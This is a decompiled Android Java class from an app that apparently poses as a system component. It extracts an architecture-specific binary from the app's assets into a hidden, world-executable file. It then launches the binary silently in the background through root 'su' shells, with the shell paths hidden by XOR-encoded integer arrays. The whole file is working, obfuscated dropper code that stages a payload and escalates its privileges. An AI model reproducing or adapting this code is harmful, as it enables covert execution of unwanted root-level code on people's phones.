package a;

import android.content.res.AssetFileDescriptor;
import android.os.Build;
import android.util.Log;
import com.android.core.binder.Dw;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.Arrays;
import java.util.concurrent.TimeUnit;

/* JADX INFO: loaded from: classes.dex */
public abstract class f {

    /* JADX INFO: renamed from: a, reason: collision with root package name */
    public static final int[] f2a = {196, 194};

    /* JADX INFO: renamed from: b, reason: collision with root package name */
    public static final int[] f3b = {57, 101, 111, 101, 98, 115, 123, 57, 110, 116, 127, 120, 57, 101, 99};

    /* JADX INFO: renamed from: c, reason: collision with root package name */
    public static final int[] f4c = {221, 129, 139, 129, 134, 151, 159, 221, 144, 155, 156, 221, 129, 135};
    public static final int[] d = {5, 89, 72, 67, 68, 5, 89, 95};

    /* JADX INFO: renamed from: e, reason: collision with root package name */
    public static final int[] f5e = {162, 254, 244, 254, 249, 232, 224, 162, 239, 228, 227, 162, 254, 229};

    /* JADX WARN: Code duplicated, block: B:8:0x0017  */
    public static String a(Dw dw) {
        String str;
        e.a.b(dw, "context");
        try {
            String[] strArr = Build.SUPPORTED_ABIS;
            e.a.a(strArr, "SUPPORTED_ABIS");
            String str2 = strArr.length == 0 ? null : strArr[0];
            if (str2 == null) {
                str = null;
            } else if (str2.startsWith("arm64")) {
                str = "a6";
            } else if (str2.startsWith("armeabi") || str2.startsWith("arm")) {
                str = "a3";
            } else {
                str = null;
            }
            if (str == null) {
                return null;
            }
            AssetFileDescriptor assetFileDescriptorOpenFd = dw.getAssets().openFd(str);
            e.a.a(assetFileDescriptorOpenFd, "openFd(...)");
            long length = assetFileDescriptorOpenFd.getLength();
            assetFileDescriptorOpenFd.close();
            if (length == 0) {
                return null;
            }
            File file = new File(dw.getFilesDir(), ".s");
            if (file.exists() && file.length() == length) {
                return file.getAbsolutePath();
            }
            InputStream inputStreamOpen = dw.getAssets().open(str);
            try {
                FileOutputStream fileOutputStream = new FileOutputStream(file);
                try {
                    if (inputStreamOpen == null) {
                        NullPointerException nullPointerException = new NullPointerException();
                        e.a.d(nullPointerException);
                        throw nullPointerException;
                    }
                    byte[] bArr = new byte[8192];
                    for (int i = inputStreamOpen.read(bArr); i >= 0; i = inputStreamOpen.read(bArr)) {
                        fileOutputStream.write(bArr, 0, i);
                    }
                    e.a.c(fileOutputStream, null);
                    e.a.c(inputStreamOpen, null);
                    if (file.length() == 0) {
                        file.delete();
                        return null;
                    }
                    file.setExecutable(true, false);
                    return file.getAbsolutePath();
                } catch (Throwable th) {
                    try {
                        throw th;
                    } catch (Throwable th2) {
                        e.a.c(fileOutputStream, th);
                        throw th2;
                    }
                }
            } catch (Throwable th3) {
                try {
                    throw th3;
                } catch (Throwable th4) {
                    e.a.c(inputStreamOpen, th3);
                    throw th4;
                }
            }
        } catch (Exception e2) {
            Log.d("G", "stage failed: " + e2.getMessage());
            return null;
        }
    }

    public static void b(String str, int i) {
        try {
            String str2 = "setsid nohup " + str + " -w " + i + " >/dev/null 2>&1 &";
            new File(str).setExecutable(true, false);
            String[] strArr = {c(f2a, 183), c(f3b, 22), c(f4c, 242), c(d, 42)};
            String[][] strArr2 = {new String[]{"-c", str2}, new String[]{"0", "-c", str2}, new String[]{"0", "sh", "-c", str2}};
            for (int i2 = 0; i2 < 4; i2++) {
                String str3 = strArr[i2];
                for (int i3 = 0; i3 < 3; i3++) {
                    String[] strArr3 = strArr2[i3];
                    try {
                        Runtime runtime = Runtime.getRuntime();
                        e.a.b(strArr3, "elements");
                        int length = strArr3.length;
                        Object[] objArrCopyOf = Arrays.copyOf(new String[]{str3}, 1 + length);
                        System.arraycopy(strArr3, 0, objArrCopyOf, 1, length);
                        if (objArrCopyOf == null) {
                            NullPointerException nullPointerException = new NullPointerException();
                            e.a.d(nullPointerException);
                            throw nullPointerException;
                        }
                        Process processExec = runtime.exec((String[]) objArrCopyOf);
                        if (!processExec.waitFor(5L, TimeUnit.SECONDS)) {
                            processExec.destroyForcibly();
                        } else if (processExec.exitValue() == 0) {
                            return;
                        }
                    } catch (Exception unused) {
                    }
                }
            }
            try {
                Runtime.getRuntime().exec(new String[]{c(f5e, 141), "-c", str2});
            } catch (Exception unused2) {
            }
        } catch (Exception e2) {
            Log.d("G", "wake failed: " + e2.getMessage());
        }
    }

    public static final String c(int[] iArr, int i) {
        e.a.b(iArr, "d");
        byte[] bArr = new byte[iArr.length];
        int length = iArr.length;
        for (int i2 = 0; i2 < length; i2++) {
            bArr[i2] = (byte) (iArr[i2] ^ i);
        }
        return new String(bArr, f.a.f8a);
    }
}
